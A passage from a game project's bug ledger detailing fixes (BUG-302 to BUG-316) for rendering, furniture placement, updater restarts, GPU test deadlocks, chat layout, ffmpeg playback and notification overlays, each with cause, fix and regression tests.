  - **The rig's gate**: the game writes the counter into every screenshot's done file (`tree_cards`: drawn patches, card patches, cards, cards in the kept window, deepest drawn patch, hide radius, far cutoff, atlas baked, floor) and a `[TreeCards]` line once a second; probe-sweep fails a vantage with `min_tree_cards` when fewer cards sit in the window or the sprite atlas is not baked (`scripts/lib/tree-cards-check.js`). `fuji-forest-ground` (so verify-runtime), `fuji-forest-hillside`, `fuji-forest-far` and `black-forest-far` carry 1,000. Red on today's code path: `fuji-forest-ground-no-floor`, the control (`card_floor` "0", `tree_cards_expect` "fail"), failed the count as it must, "0 cards in the kept window of 0 carried by 0 of 3111 drawn patches (deepest 13; ... far 100 m; ... floor off)", and passes only by failing. `scripts/tests/tree-cards-check.test.js` (red with the count taken from the cards carried instead of the cards in the window: "cards carried but all discarded passed the gate").
- **Lesson**: a stage that needs a deeper level than the default install builds is a stage that does not exist for players, and the developer's machine had been hiding it with a stray folder for months. When a pipeline stage depends on another subsystem's configuration, count what the stage drew on the configuration players have, and make a picture's gate read that count rather than trust that the picture contains it.

## BUG-302: an in-app update brought a person's background-launched game back hidden (FIXED 2026-11-14, found 2026-11-14)

**Found by** the batch critic over v0.1559.0..47658aab9. Not operator-reported; nobody updates in-app today (the updater offers only signed releases).
- **Symptom**: a person who started HumanityOS from a terminal, a .bat file or another launcher (it opens behind the other windows, visible) and then updated in-app got the restarted game back invisible: DWM-cloaked, no taskbar button, no Alt+Tab entry, silent, and impossible to click into; only Task Manager could end it, and it wrote a developer line to the boot ledger.
- **Cause**: the restart script (`updater::create_restart_script`) wrote `set HUMANITY_NO_FOCUS=1` for every background launch. Since 8278f84f7 (hidden rig boots) NO_FOCUS also means "a developer asked for a quiet boot", which `engine::rig_window` hides.
- **Fix**: `updater::restart_focus_line(behind, quiet)`: a foreground game comes back foreground (TAKE_FOCUS), a quiet developer boot comes back quiet (NO_FOCUS), and a background launch nobody asked to be quiet sets neither, so its cmd.exe parent brings it back behind the other windows and visible, as it started.
- **Held by**: `updater::tests::an_update_never_hides_a_persons_game` (seen red with the old rule: "a person's background launch comes back hidden: Some(\"set HUMANITY_NO_FOCUS=1\")").

## BUG-303: the relay's room graph gave Row Street's alleys and green no exits (FIXED 2026-11-14, found 2026-11-14)

**Found by** the batch critic. Not operator-reported.
- **Symptom**: game_look and game_perceive in Row Green said it had no exits, and on Row Street listed no alleys, while the place list the same ship gives the characters' dialogue joined them.
- **Cause**: `relay::handlers::ship_world::shared_rooms` built exits from corridors, plot doors and labelled volumes only; Row Street's joins are open stretches of the zones' shells (`ShipStructure::open_span_joins`), not corridors.
- **Fix**: `shared_rooms` adds each zone's open-span joins as exits, each way once, after the corridors.
- **Held by**: `relay::handlers::ship_world::tests::row_streets_open_joins_are_exits` (seen red: "row-green-1 has no exit to an alley: []"), which also checks no room lists an exit twice.

## BUG-304: the music's streaming thread never ended once a long recording had streamed (FIXED 2026-11-14, found 2026-11-14)

**Found by** the batch critic. Not operator-reported.
- **Symptom**: after the first streamed note, a worker thread woke every few milliseconds for the rest of the run, with the music off and every score gone, holding its rings (about 4 MiB).
- **Cause**: the worker loops while its pool has another owner, and `SampleBank::clear` (the music's idle let-go, and every build with the reuse switch off) dropped the decoded recordings but kept the bank's `streamer`.
- **Fix**: `SampleBank::clear` drops the streamer too; the worker ends once the last playing note gives its ring back, and a later streamed note makes a fresh pool.
- **Held by**: `instrument_packs::stream_tests::letting_go_of_the_recordings_lets_go_of_the_streaming_thread` (seen red: "the rings outlive the let-go: 4194304 bytes still held").

## BUG-305: an off-screen view with a frosted film in sight panicked in wgpu validation (FIXED 2026-11-14, found 2026-11-14)

**Found by** the storeys rig (the upper-hall screenshot, a hi-res off-screen view). Not operator-reported.
- **Symptom**: "Attachments have differing sizes: the depth attachment's texture view has extent (1600, 900, 1) but is followed by the color attachment at index 0's texture view which has (2560, 1387, 1)", a panic, whenever an off-screen view (a hi-res screenshot, a camera screen, a map tile) rendered with a film in its see-through list.
- **Cause**: the film blur's coverage pass (`renderer/film_blur.rs`) paired its coverage mark, sized to the window, with `self.depth_view`, which `begin_view_depth` and `set_depth_target_size` swap to the view's size for the length of an off-screen render; the view's scene is also a scratch target the pyramid never read.
- **Fix**: `film_blur_ready` asks `blur_fits`: the depth target must be the pyramid's size and the frame the window's own, else the blur stands down and the films are drawn whole (the off look). The coverage pass moved into `FilmBlur::encode_coverage`, which checks the same and records nothing against a depth of another size. A hi-res screenshot therefore shows the films unblurred (said in the file's header).
- **Held by**: `film_blur::tests::the_blur_stands_down_where_the_depth_is_not_the_windows` and, on the GPU, `a_film_in_a_view_of_another_size_records_no_coverage_and_no_validation_error` (seen red with `blur_fits` answering true: the same "Attachments have differing sizes" error, 40 x 20 against 64 x 32).

## BUG-306: the storeys rig walked its bedroom and wall legs through furniture the walk now stops at (FIXED 2026-11-14, found 2026-11-14)

**Found by** the release check of v0.1561.0 (`just verify-storeys`, 74/76, twice, and the same on v0.1560.0's archived exe). Not operator-reported. A rig defect: the game was right.
- **Symptom**: two checks failed on every build: `bedroom.arrived` ("ended at (41.17, 36.40) eye 4.70 on the floor at 3.00; the route ends at (39.50, 35.00) inside the bedroom", the walk "still 0.28 m from (41.45, 36.4) after 10 holds") and `wall_upstairs.held` ("the body went from 1.50 m to 1.00 m off the wall upstairs ... it never walked up to it"). The rig last ran clean on 2026-10-22.
- **Cause**: since 2026-11-13 (7c7a616aa) the player's walk stops at every placed piece of furniture the way the crowd does (`Footprint::of_placed`, `crowd_walk::furniture_walls_near`). The pieces had stood where they are since before the rig's last clean run; the walk used to pass through them, and the rig's route went through two. The bedroom leg ran north from the door at x 41.45 through shelf_6 (x 41.47 to 42.03, z 36.15 to 37.05, against the room's east wall beside the door): the body slid west along its side to x 41.17, the shelf's face less the 0.3 m radius. The wall leg walked east from (43.5, 34.0) into wardrobe_3 (x 44.3 to 44.9) and stopped at x 44.0, its face less the radius. `buildPlan` (scripts/lib/storeys-judge.js) checked the route against the walls only, so nothing refused it before the boot. A person is stopped at both pieces too and walks round them (the door's west half is clear; the dressing room is open between its wardrobes and the mirror on U7), so the game and the homestead's furniture did not change.
- **Fix**: scripts/lib/home-furniture.js reads data/machines/home.ron into the footprints `of_placed` makes (catalog shapes and sizes, instances, arrays expanded) with the knee-to-eye rule and an exact clearance for a straight walk. `buildPlan` checks every walked leg, every held walk (into the wall, the guard, the hatch's gate, onto the called car) and every placement no leg walks from (the jumps, the climb, the screenshots) against the furniture of its storey, keeping the radius and `FURNITURE_SLACK_M` (0.1 m) clear, and refuses to boot naming the piece. The route moved: the bedroom leg goes north through the door to (41.45, 37.45), west to (40.6, 37.45), and on to the same end (39.5, 35.0); the wall leg starts at (43.5, 35.4), between the wardrobes and the mirror, still 1.5 m off U7 facing east; the bedroom screenshot stands at (41.0, 36.0).
- **Held by**: the BUG-306 test in scripts/tests/storeys-judge.test.js (seen red: with the furniture check made a no-op the old route plans with no problems; with it, four, naming shelf_6 three times and wardrobe_3 once), scripts/tests/home-furniture.test.js, and `just verify-storeys` itself, which now refuses before booting when furniture stands in its way. After the fix it passed 76/76 on the v0.1561.0 release candidate (2026-11-14, run 20261114-194226): `bedroom.arrived` ended at (39.48, 34.96) and `wall_upstairs.held` walked from 1.50 m to 0.35 m off U7 and was held there.

## BUG-307: the near sun view put every neighbour's yard in shade at noon (FIXED 2026-11-14, found 2026-11-14)

**Found by** the Row Street follow-up agent, after the neighbours' houses got their room light. Not operator-reported.
- **Symptom**: at noon a neighbour's yard floor read about 80 of 255 where your own yard and the green read 199; with the near sun view off (showcase `near_levels` "0") or the sun's shadows off, 201. Their upper rooms were shaded the same way.
- **Cause**: TWO covers over every neighbour's plot that your own plot does not have, both cast from since the near sun view (2026-11-10) draws the scene list's homes and hull into the sun's shadow map. (1) A neighbour's home was baked all opaque (`HomeStructure::bake_shell_groups`): its GLASS roof drawn as the concrete ceiling, one up-facing quad over the whole plot box, house and yard, which nobody sees from below and so looked harmless; your own glass roof rides the transparent ceiling buffer and casts only partially. (2) The hull's top plating (`hull::hull_geom`) is cut open over every glass zone roof, your home's among them, but a neighbour's plot was wrapped shut ("a neighbour's own roof is drawn opaque"). Making the roof glass alone changed nothing in the game (the neighbour's yard read the same 82.6 codes): the plating shaded it as well.
- **Fix**: `HomeStructure::bake_shell` with the glass kept: a neighbour's glass roof goes into the ceilings (the transparent ceiling pass the zones' glass roofs are drawn in, `ShipStructure::any_glass_roof` now counting it) and its glass slabs into one see-through floor in the glass roof's look, so the sun comes through them as through your own; and the hull cuts its top plating open over each neighbour drawn with a glass roof, as over a glass zone roof. Walls, solid slabs, trim and an opaque roof (the cabins') still cast, and a cabin's plating stays shut. The all-opaque bake and the shut plating stay as the red twin, showcase `neighbour_glass` "0" (crates/humanity-ship/src/neighbours.rs `GLASS_DRAWN`).
- **Held by**: `neighbours::sky_tests::a_neighbours_open_yard_sees_the_sky_as_your_own_does`, the game's meshes and hull plating (seen red on main: "at the noon sun (0.00, 1.00, 0.00) the neighbour r2's yard sees the sun from 0% of its points, your own r1's from 100%", and the same with only the roof fixed), `home_structure::mesh_tests::a_neighbours_shell_keeps_its_glass` (seen red with the glass ignored: "the glass roof bakes -0 m2 of glass at 6, want 100"), `hull::tests::shipped_hull_profile_wraps_the_shipped_ship` (counts the neighbours' glass roofs among the holes; red with them held back), and the yards gate over the pixels, `node scripts/home-shadow-metrics.mjs --yards <sweep of tests/visual/row-yards-vantages.json> --arm glass` (seen red on main's capture: "your own yard 199.8, the neighbour's 82.6 (darker by 117.2 codes)", and on the roof-only build's glass arm, the same 82.6).

## BUG-308: the full library test run froze in the GPU tests: NVIDIA's OpenGL and Vulkan driver deadlocked against the loader lock (FIXED 2026-11-14, found 2026-11-14)

**Found by** five agents and the orchestrator, whose `just test-lib` / `just verify` stopped printing at about 4,140 of 4,440 engine tests and ran into the 40-minute limit, run after run. Not operator-reported.
- **Symptom**: libtest printed nothing for 15 minutes, its 60-second warnings included; lib-tests.js listed twelve suspects (renderer::scene_target, room_probes, billboard_bake, shadow_gpu, shadow_transmit, film_blur, and ship_stores' long clock test). Each passed alone.
- **Proven, not guessed**: a dbghelp thread dump of the frozen program (every thread's stack). Reproduced in 4 of 13 runs (1 of 3 runs of `renderer::`, 3 of 10 runs of the GPU modules alone), no game needed. In all four: a "wgpu-hal WGL Instance Thread" (the hidden-window thread wgpu's OpenGL backend starts for every instance) was exiting because its test dropped its instance, inside `LdrShutdownThread` holding the loader lock, in nvoglv64.dll's `DllMain` waiting for a driver lock; another test held that driver lock, once in `wglMakeCurrent` waiting for a driver thread to exit, three times inside the Vulkan driver calling `LoadLibrary` (behind OBS's Vulkan layer); every other exiting thread (finished CPU tests, the thread pool) and every `LoadLibrary` (shadow_gpu's `D3D12CreateDevice`) waited for the loader lock, and libtest's main thread waited in `join()` on one of them.
- **Cause**: each GPU test made its own `wgpu::Instance::default()`, which in a debug build is every backend (Vulkan, OpenGL and DX12) with debug layers, so every test loaded NVIDIA's OpenGL and Vulkan driver and the machine's Vulkan implicit layers, and twelve tests made and dropped instances side by side. The game never does: on Windows the renderer uses DX12 only.
- **Fix**: `src/renderer/test_gpu.rs`, the one way a test gets a device: ONE instance and adapter for the program on the game's backends (DX12 on Windows), never dropped; a turn so GPU tests run one at a time (CPU tests stay parallel); the adapter and devices asked for on one long-lived thread with a 60 s timeout that fails the test by name (and every later GPU test at once); a watchdog that names a test holding the GPU past 60 s on stderr, around libtest's capture, and stops the program past 10 minutes. All eleven GPU test sites use it; `tests/gpu_test_gate_lint.rs` fails on any test that opens an instance, adapter or device itself (seen red on main's tree, 11 files, and on a planted `request_adapter`). scripts/lib-tests.js passes `HUMANITY_TEST_GPU_TURN` and names the turn's holder on a stop or a crash. ship_stores' clock test (73 s, never failed, first in every suspect list) runs its three speeds side by side.
- **Held by**: `renderer::test_gpu::tests::*` (the turn, the self-wait, the game's backend) and `tests/gpu_test_gate_lint.rs`.
- **Lesson**: a freeze in a test run is a thread dump away from an answer: the 2026-11-01 entry (BUG-222, beside helldivers2.exe) blamed the GPU driver without one, and the guess pointed at the game instead of at the tests' own backends.

## BUG-309: furniture stood off its walls or in them, 96 pieces across the shipped homes (FIXED 2026-11-14, found 2026-11-14)

**Found by** the storeys rig's furniture reader (BUG-306's work). Not operator-reported.
- **Symptom**: the homestead's dressing-room mirror (mirror_2) hung 0.185 m out from the upper wall U7 and stopped a body before the wall did; the bedroom's shelf (shelf_6) stood 0.08 m inside the bedroom's east wall. A check over every shipped home found 96 such pieces in 9 machine files: wardrobes and bookshelves 5 to 10 cm off the walls they back onto, shelves and pantry cabinets up to 10 cm into walls, mirrors, wall basins and wall screens hanging 7 to 26 cm out in the air, the household homestead's single beds 2.5 cm into a wall.
- **Cause**: two. The placements were typed by hand and nothing checked a piece's sides against the walls (the room test holds only its centre in its room). And `machines::zone_world_pos` kept every piece's centre a flat 0.3 m inside its zone whatever its size, so nothing thinner than 0.6 m could stand flush against a home's shell: the bathroom mirror on the east shell, written at x 54.8 (flush at 54.955), was drawn at 54.7; the Commons' recreation screen, written flush on its west wall at 0.06, hung at 0.3; the cabin's nightstand and desk were pushed off the walls they were written against.
- **Fix**: the clamp keeps the piece's footprint inside its zone (`plan_half_extents`, `drawn_size`), in `placements` and the world load alike; every flagged piece moved to the flush centre the check names (one move made a new overlap, so its neighbour moved with it; a before-and-after survey of every pair of pieces found no other). The mirror's catalog box (0.03 m deep) took its model's depth (0.266 m, bathroommirror.gltf fitted to 0.8 m): flush as the thin box, its frame stood 0.12 m inside the wall in the game. shelf_6 also moved 5 cm north, so the storeys route keeps 0.45 m from it.
- **Held by**: `furniture_fit_tests::every_placed_piece_is_flush_with_its_wall_and_in_none` (every shipped design with every household's machine file its starts give it; seen red on the day's data, 96 pieces, and on a copy with the two pieces moved back) and `machines::tests::a_thin_piece_stands_flush_against_the_zones_edge` (seen red with the old clamp: 54.7 for 54.985).

## BUG-310: the homestead's glass roof looked like no roof at all (FIXED 2026-11-14, found 2026-11-14)

**Found by** the storeys rig's screenshots (upper_hall, bedroom; 2026-10-22 and 2026-11-14 alike). Not operator-reported.
- **Symptom**: from the upper floor's rooms the stars showed straight overhead where a ceiling would be, with nothing to show a roof was there.
- **Cause**: not a missing or culled ceiling: the homestead's upper rooms rise to the shell's glass roof by design (docs/design/homestead-upper-floor.md), and the roof is drawn, in the transparent pass, double-sided, its normal turned to the viewer. But it was one flat 55 x 89 m pane at 0.22 alpha with no frame, lit only in a patch right over a lamp, so it read as nothing.
- **Fix**: a glass roof is drawn on its glazing bars, as every glass roof is laid: wall_materials.ron's glass row says how (`glazing`: 1.2 x 2.4 m panes on 60 x 120 mm aluminium bars), `home_structure::glass_roof_frame` builds them, and the engine draws them (`homestead_roof_frame`) exactly when the glass roof is, out of build mode's top-down view and the map's level cut.
- **Held by**: `home_structure::mesh_tests::a_glass_roof_is_carried_on_glazing_bars` (seen red with the glass row's `glazing` taken out: "the glass roof of a 55 x 89 m body has no glazing bars").

## BUG-311: the chat's text box drew under the window's bottom edge in a channel with the who-can-read line (FIXED 2026-11-15, found 2026-11-15)

**Reported by** the operator, v0.1561.0, on #fire-disciples (a Commons room): "I can't see the chat bar to type in for some reason", then "the chat bar is even off screen when I mute the wip notice. That means code is pushing the chat bar off screen."
- **Symptom**: the line above the box ("Anyone can read this, even without signing up.") showed at the bottom of the chat, and the box you type in was below the window, whether or not the unfinished-software warning was shown.
- **Cause**: the input bar reserves its height from last frame's measurement, its parts other than the text box plus the box (src/gui/pages/chat.rs, `INPUT_BAR_REST_ID`, `INPUT_BOX_H_ID`). The box's height was recorded as its scroll area's `inner_rect`, which egui reports at the minimum scrolled height (64 px) whatever the box shows (21 px at the default text size), so the bar's other parts read 64 px short. While they came to less than 64 px the difference went negative, nothing was recorded, and the first-frame 52 px estimate stood in and happened to fit; the who-can-read line (chat access levels, 2026-11-02) made them taller, the measurement went positive, and the bar reserved about 22 px for about 70 px of content. Not the warning strip, which is a bottom panel added before the page and was already accounted for.
- **Fix**: the box's height is the space its allocation took in the row (`composer_alloc.response.rect.height()`).
- **Held by**: `gui::pages::chat::composer_tests::the_box_stands_above_the_warning_with_its_line` (the app's frame order: warning, then the chat, on a Commons room with the line; and again with the warning muted). Seen red with the old measurement: "the whole box stands above the warning (its top at 776): drawn [[249.0 786.0] - [827.5 807.0]]".

## BUG-312: a short film through ffmpeg never showed a picture on a busy machine (FIXED 2026-11-15, found 2026-11-15)

**Found by** the timing-flake sweep of 2026-11-15: `open_path_plays_an_mp4_through_ffmpeg_as_it_goes` and `open_path_plays_a_whole_video_disc_from_its_folder` failed four full test runs each on 2026-11-14 and 15 ("pictures from ffmpeg: 0", "pictures from the disc: 0") and passed alone. Not operator-reported.
- **Symptom**: on a machine with every core busy, the 2 s fixture opened through the person's ffmpeg showed no picture at all for 10 s; a longer film skipped its first seconds.
- **Cause**: a film on the ffmpeg road starts an ffmpeg process at its start and at every seek (`src/media/stream.rs`), and the player's clock ran from the moment play was asked for. With every core busy the process took 2.4 to 5.7 s to hand over its first picture (the same day's time-to-first-picture readings), longer than the clip: its clock reached the end, the screen wrapped it to the start, the wrap's seek started ffmpeg again, and that one was late too, round after round.
- **Fix**: `VideoPlayer::hold_for_first_picture` (`src/media/mod.rs`): for a stream, the clock stands still, and the sound with it, from a start or a seek until the first picture after it is decoded, then runs on from there, as a player buffers before it plays. The decoders inside the app start no process and are left as they were.
- **Held by**: `media::stream::tests::a_slow_ffmpeg_start_skips_no_picture` (a tests-only `slow_start` makes every picture pass wait 3 s before it starts ffmpeg; seen red with the hold taken out of `poll`: "the clock waited for the first picture: it read 2.000 s when the picture came after 3.41 s"); the two provider tests keep a 60 s hang guard.
- **Lesson**: a test that fails only under load can be a real defect only load shows; the ledger line was the lead, the slowed-start test the proof without load.

## BUG-313: furniture boxes did not match the models drawn for them, and wall-backed furniture stood in the new skirting (FIXED 2026-11-15, found 2026-11-14)

**Found by** the model inspector's catalog check (docs/design/model-inspector.md, rung 1) and, for the skirting, by room finishes rung 1 landing the same day. Not operator-reported.
- **Symptom**: 11 catalog rows in data/machines drew a model that did not fit the box the walk, the collision and BUG-309's flush placement follow: the double bed (fitted to 0.60 m tall, 1.53 x 1.80 m) lay across a single bed's 2.00 x 1.00 m box, so a body walked into its foot and stopped short of its side; the bookshelf's box was 0.35 m deep under a 0.57 m model (its back 0.22 m in the wall behind it); the wardrobe's 1.20 m box stood 0.26 m beside its doors; the couch, chair, freezer and nightstand were 10 to 30% off; the solo homestead's side table, shelf, pantry cabinet and tool rack were the doll's-house sizes the family home had fixed in v0.1324 (its pantry cabinet a 1.91 x 2.00 m block across a 2.00 x 0.60 m box). Separately, once the skirting was swept along every room (2026-11-15), every piece placed flush against a wall stood 15 to 20 mm into it.
- **Cause**: the boxes were typed from real furniture while the fit (`GltfCpuMesh::fit_for_machine`) scales each model uniformly to the row's height, so a model with other proportions, or authored lying across its box, was drawn one size and collided another, and nothing compared the two. The flush rule stood a piece against the wall's face, written before the room had a skirting.
- **Fix**: every box is its model's fitted footprint at a real height, each row's comment saying where the height comes from; `MachineDef::model_yaw` turns a model inside its box (the bed's 270, read by the fit and draw, the anchors, the inspector on both apps and the command line), and the bed took a queen bed's length (2.04 x 1.73 m at 0.68 m, its anchors grown to match); every re-sized piece was re-placed in all nine machine files (the row houses' and homesteads' beds turned to stand head to a wall, the household homestead's clear of its bedroom door); the flush rule stands a wall-backed piece against the skirting's face (the skirting resolved as the trim bake resolves it), or the wall's face for a model that clears it (`MachineDef::clears_skirting`, the desk on legs), and every piece the check named (81 findings in its first round) moved to it; the storeys rig's bedroom shot moved 2 cm to keep 0.40 m from the shelf that moved. The six SimReady medical rows name the Medical Bay download pack (14.7 MB, Settings > Graphics > Furniture models): the check names the pack instead of judging the row, and each such piece's card says it is a plain box until the pack is installed and where to get it.
- **Held by**: `gui::model_view::inspect_tests::every_catalog_box_fits_its_fitted_model` and its twin in `scripts/tests/model-inspect.test.js` (failing on any row off its model not in `data/models/catalog_fit_exceptions.json`; seen red with the wardrobe's box back at 1.20 m), `the_model_turns_the_way_its_row_says` (seen red with the turn's sign flipped), `a_row_that_clears_the_skirting_has_room_for_it` (seen red on the nightstand), `furniture_fit_tests::a_piece_against_a_wall_stands_against_its_skirting` (seen red with the wall-face rule) and `every_placed_piece_is_flush_with_its_wall_and_in_none`.

## BUG-314: the first step of a world billed every air handler, scrubber, fan, humidifier and heater at its full draw (FIXED 2026-11-15, found 2026-11-15)

**Found by** the headless sim runner's split-step test (docs/design/headless-sim-runner.md, increment 2), the first time it ran. Not operator-reported.
- **Symptom**: two minutes of the homestead stepped at 60 s left the batteries 51.3 Wh lower than the same two minutes at the windowed frame's 1/60 s (15906.5 against 15957.8 Wh); at 10 s, 7.8 Wh lower. Over two game hours it fell inside the 60 s step's tolerance, so only a short span showed it.
- **Cause**: every load the air step drives (an exhaust fan, a humidifier, an air handler, a CO2 scrubber, a heater) spawned with its full draw as its live draw (`PowerConsumer::draw_watts`), and its controller (farming::humidity, systems::life_support) writes the real draw every step, but the electrical sim ticks before the air step, so the first step of a world integrated the spawn draws: the homestead's seven 325 W air handlers and its 860 W recycler at 4,377 W against the 1,242 W they settle to the moment the air step runs. In the windowed game that was 1/60 s of 3.1 kW (0.015 Wh, invisible); a coarse step bills it for the whole step.
- **Fix**: those loads start idle (`src/engine/home_spawn.rs`, the way a work station starts idle until a craft raises it); the air step's first write sets their draw. The one-step lag of a controller's draw behind the electrical sim remains for a load whose duty changes mid-run (the design's "a tick's lag between demand and supply"); it is what the step ladder measures.
- **Held by**: `engine::frame_sim::tests::a_span_stepped_at_the_frames_dt_and_coarsely_agrees` (the failure above was its red), and `engine::home_spawn::tests::shipped_air_handler_and_scrubber_spawn_what_the_air_step_reads` (the handler spawns with its 325 W rating and a live draw of 0).
- **Lesson**: a value set by one system and integrated by an earlier one is a step stale; at the frame's dt nobody can see it, and the first coarse step shows it whole. Compare a short span at the frame's dt as well as a long one at coarse steps: the long one averaged this away.

## BUG-315: furniture stood in doorways, the kitchen counter across the pantry's door (FIXED 2026-11-15, found 2026-11-15)

**Found by** the room finishes rung 2 builder's kitchen screenshot that day (the counter standing across a door), and in full by the test written for it. Not operator-reported.
- **Symptom**: in the homestead's kitchen the counter (kitchen_counter_1, data/machines/home.ron) ran along the pantry wall straight across the pantry's 1.6 m sliding door, 2 cm from it, so with the walk stopping at furniture (2026-11-13) nobody could step through that door. The test found 19 pieces in 7 of the nine homes standing in a doorway's clear zone: the workshop's extinguisher stand in front of its 3 m door, shelves beside the entry's, the aquaponics room's and the bedroom's doors, circulation fans hung 2.0 m up in front of two orchard doorways with no wall behind them, the grain mill by the kitchen's door to the great room, two composters (the one-person homestead's in the middle of a room 2 m deep behind a 2.6 m door, its middle cut off), beds in six bedrooms, two grow beds at yard doors, and the cabin's bed by its front door. And scripts/home-vantages.json's six rows for the upstairs rooms (bedroom, dressing room, bathroom, wet room, study) kept the 1.7 m eye they had before the quiet wing went upstairs, so `10-bedroom` photographed the dining room.
- **Cause**: nothing held a doorway clear. BUG-313's furniture fix checked "no new piece in front of an interior door" with a one-off survey, not a kept test, and the photo rows were never read against the layout.
- **Fix**: `doorway_tests::no_piece_stands_in_a_doorway` holds, in every shipped home with every household, a zone in front of every doorway (each interior door that opens, on both sides, since a swinging door swings away from whoever opens it; each cut through the shell, on the home's side; not a row house's yard line) the doorway's full width and 1.22 m deep clear of every piece: the 2010 ADA Standards' push-side front approach, 48 inches (1220 mm), quoted in the test from access-board.gov (read 2026-11-15), applied here inside homes and to wide sliding doorways, which the standard does not cover. `every_room_is_walked_into_round_its_furniture` builds each storey's floor as the crowd's navigation mesh does, at the player's 0.3 m radius, and holds a body standing a step inside every doorway and walking from one of each room's doorways to its middle. Every piece moved along its wall or turned, never shrunk, no door moved, BUG-309's flush rule and BUG-313's skirting rule kept (each before and after, home-local x, z): home.ron kitchen_counter_1 (37.0, 46.405) to (35.58, 46.405), into the kitchen's south-west corner, with kitchen_sink_1 and mixer_tap_1 (36.7) to (35.28); grain_mill_1 (40.6, 50.5) to (39.6, 50.5); extinguisher_stand_1 (26.2, 30.7) to (28.45, 30.7), east of the workshop door; shelf_1 (52.348, 42.2) to (52.348, 38.52), the entry's north-west corner; shelf_21 (9.67, 66.0) to (9.67, 64.8); shelf_6 (41.652, 36.55) to (41.652, 34.0) upstairs. household_homestead.ron bed_1 (9.965, 24.113) to (9.8, 24.113); fan_orchard_5 (36.4, 18.5) to (36.106, 20.0), on the wall beside the door; composter_1 (53.5, 16.0) to (54.3, 16.0). one_person_homestead.ron bed_1 (6.887, 19.6) to (6.887, 19.7); fan_greenhouse_4 (11.3, 13.5) to (11.3, 14.2); fan_orchard_3 (18.4, 10.0) to (18.106, 12.0), on the wall; composter_1 (33.0, 10.5) to (33.605, 10.5), against the far wall's skirting. row_house_three_bedroom.ron grow_bed_1 (13.5, 1.2) to (13.85, 1.2). row_house_friends.ron grow_bed_2 (16.0, 5.3) to (16.35, 5.3) and grow_bed_1 with it to stay in line; bed_single_1 (4.25, 2.3) to (4.2, 2.3); bed_single_3 (12.4, 1.0) to (12.4, 0.498) and bed_single_4 (12.4, 5.6) to (12.4, 6.002), each flush against the shell's skirting. cabin.ron, re-laid round its front door (a 3.15 x 2.5 m room, no other way for a 2 m bed to clear the door): bed_single_1 (2.102, 0.498) turned 0 to 270 to (2.65, 1.05), along the east wall, head to the south; nightstand_1 (0.812, 0.273) to (1.88, 0.273) by its head; wardrobe_1 (0.63, 2.157) turned 0 to 180 to (0.52, 0.345), the south-west corner; desk_1 (2.42, 2.12) to (1.45, 2.12) and chair_1 (2.4, 1.45) to (1.75, 1.55), the north wall; wall_screen_1 (3.09, 1.25) turned 90 to 0 to (1.45, 2.44), over the desk, facing the bed. The six upstairs photo rows went up to a 4.7 m eye (the wet room's turned to face its shower and washer, yaw -1.9 to -0.3), and `home_vantage_tests::every_home_vantage_stands_in_the_room_it_names` holds each row's point inside the room it names, on its storey and in no piece. The storeys rig's shelf_6 notes and its BUG-306 twin (which puts the shelf back where it stood, on a copy) follow the shelf.
- **Held by**: `doorway_tests::no_piece_stands_in_a_doorway` (red on the day's data, 19 findings; the counter and the cabin's bed put back on copies are caught), `doorway_tests::every_room_is_walked_into_round_its_furniture` (red, 4; the counter and the one-person composter put back are caught) and `home_vantage_tests::every_home_vantage_stands_in_the_room_it_names` (red, the six upstairs rows; `10-bedroom` back at 1.7 m is caught).

## BUG-316: the first-run "Choose your privacy" window did not close on a click, under a pile of garden notices (FIXED 2026-11-15, found 2026-11-15)

**Found by** verify-copresence on a fresh sandbox (run 20261115-203629, 20/22: "clicked "Use this privacy level" but it is STILL drawn", the window then over the walker), and by two other agents' worktrees the same day; the rig's long-lived sandbox passed 22/22 only because it had answered the window in an earlier run. Not operator-reported.
- **Symptom**: a brand-new identity entering the world is asked its privacy level, and a click on "Use this privacy level" did nothing. A PERSON'S click failed as the rig's did: the rig's click is egui's own pointer input, the events a mouse gives (engine/ipc.rs `poll_ui_request`), and the headless egui test below fails the same way with the app's code from before the fix. The view at the click (the rig's new view_fail.png) shows why: seven four-line notices about flowering beds ("The sunflower plants in oilbed 8 are flowering, and indoors nothing carries their pollen...") stacked up the middle of the screen over the window, its button under them. Each lives 12 s (`NOTICE_LIFE`), so the window could be answered only once they faded, and nothing on screen said so.
- **Cause**, three things together:
  1. **Toasts took clicks.** They were egui Areas (`interactable(false)`) on layer 1, and egui 0.31 gives every Area a widget rect the size of what it holds, `interactable(false)` included, its label one more; its hit test stops at the topmost layer with a widget over the pointer (the BUG-076 class). The dev IPC's new answer named it: the press landed on a Tooltip-layer widget, rect [916.9, 879.5, 1660.1, 989.5] px, over the button at y 889 to 911, while egui counted the privacy window as the layer on top there.
  2. **The world's held notices came out on the question's frame.** Since BUG-253's fix (f6631f02b, 2026-11-06) what the world says before the person enters waits and is shown on the frame they enter; a brand-new identity is asked its privacy level as it connects, so the pile landed on the question.
  3. **Each bed was told twice** within a second (the home's world, then the server's after "Now playing the server save", engine/save_slot.rs): eight notices for four beds, stacked to seven (the cap).
- **Since when**: toasts have taken the clicks under them since they were Areas with labels (before navigation rung 3 too, in egui's Foreground); the pile over the question came with f6631f02b (2026-11-06), which let the held notices out together on entering. The rig's last click on this window from a fresh identity passed on 2026-10-03 (runs/20261003-091404 in the old sandbox); every archived build from v0.1559.0 (2026-11-13) to v0.1563.0 fails on a fresh sandbox (each run 2026-11-15). No archived build older than v0.1559.0 exists, so f6631f02b is named from reading the code and the evidence, not by a bisect.
- **Fix**: (1) toasts are PAINTED (`layers::painter` on layer 1, widgets/mod.rs `draw_toasts`), registering no widget, so a click goes through to what is under them; (2) the same words are never stacked twice (`GuiState::push_toast`: told again, a toast comes back to the top with a fresh life); (3) the world's notices wait while a popup asks for a decision (the privacy choice, the passphrase at start, the death screen): `layers::deciding`, read once a frame into `GuiState::decision_open` by engine/frame_ui_run.rs, holds `world_notice` and `note_world_frame`'s release (gui/world_entry.rs); replies and the app's own notices are not held. The first-connect open rule moved into privacy.rs `first_connect_prompt`, which the app and the test draw alike.
- **The rig**: every verify-copresence run, every mode, is a brand-new identity (scripts/lib/rig-identity.js forgets the sandbox's config.json and the autopilot's seed at setupRig; only the --plots reboot leg keeps its identity, on purpose: it proves the server remembers that identity's plot). Step 5b, the menu entry and --starts REQUIRE the window to be asked and closed (`clearFirstRunWindows({ mustAsk })`; the --starts judge's new `view_clear`). When it stays, the rig records the game's answers and a view_fail.png, and the dev IPC's click answer now says what the press landed on (`press_lands_on`, `layer_at_pointer`, `egui_pointer_px`).
